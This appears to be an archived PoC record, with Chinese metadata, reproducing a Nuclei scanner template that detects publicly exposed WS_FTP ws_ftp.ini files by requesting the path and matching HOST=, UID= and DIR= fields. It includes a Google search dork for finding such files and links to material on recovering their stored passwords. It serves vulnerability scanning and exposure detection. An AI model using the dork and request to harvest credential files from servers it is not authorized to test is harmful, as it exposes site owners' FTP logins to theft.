---
title: 'ws-ftp-ini: WS FTP File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ipswitch
product: ws-ftp-ini
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/ws-ftp-ini.yaml
biupoc_url: https://poc.biu.life/ti/rE1-2t00dcldpnsaLY1YdGs04dzD2KWiCNrQq_w6GX3VljHHMWkC2xpnUO1sz3kDP_n1K1419rFHLA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/files/ws-ftp-ini.yaml
- https://www.exploit-db.com/ghdb/6887
- https://insecure.org/sploits/ws_ftp.ini.pathetic.crypt.html
- https://securityxploded.com/ws_ftp-password-secrets.php
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
---

# ws-ftp-ini: WS FTP File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rE1-2t00dcldpnsaLY1YdGs04dzD2KWiCNrQq_w6GX3VljHHMWkC2xpnUO1sz3kDP_n1K1419rFHLA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ws-ftp-ini
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WS FTP file is disclosed.

## PoC

```yaml
id: ws-ftp-ini

info:
  name: WS FTP File Disclosure
  author: DhiyaneshDK
  severity: low
  description: WS FTP file is disclosed.
  classification:
    cpe: cpe:2.3:a:ipswitch:ws_ftp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: ipswitch
    product: ws_ftp
    google-query: intitle:"Index of" ws_ftp.ini
  tags: exposure,ftp,files,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/ws_ftp.ini'

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'HOST='
          - 'UID='
          - 'DIR='
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ccc2388b39ed022cd2c81f6fa786ad13fa6841c23d57d4dadd049527c02dd902022100ffa8f202ef2563f88549a26afca82eceef60720b4131d88057ab6d2c11b5d450:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ws-ftp-ini-ws-ftp-file-disclosure.yaml`](../../pocs/2025/2025_ws-ftp-ini-ws-ftp-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/ws-ftp-ini.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/files/ws-ftp-ini.yaml
- https://www.exploit-db.com/ghdb/6887
- https://insecure.org/sploits/ws_ftp.ini.pathetic.crypt.html
- https://securityxploded.com/ws_ftp-password-secrets.php
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
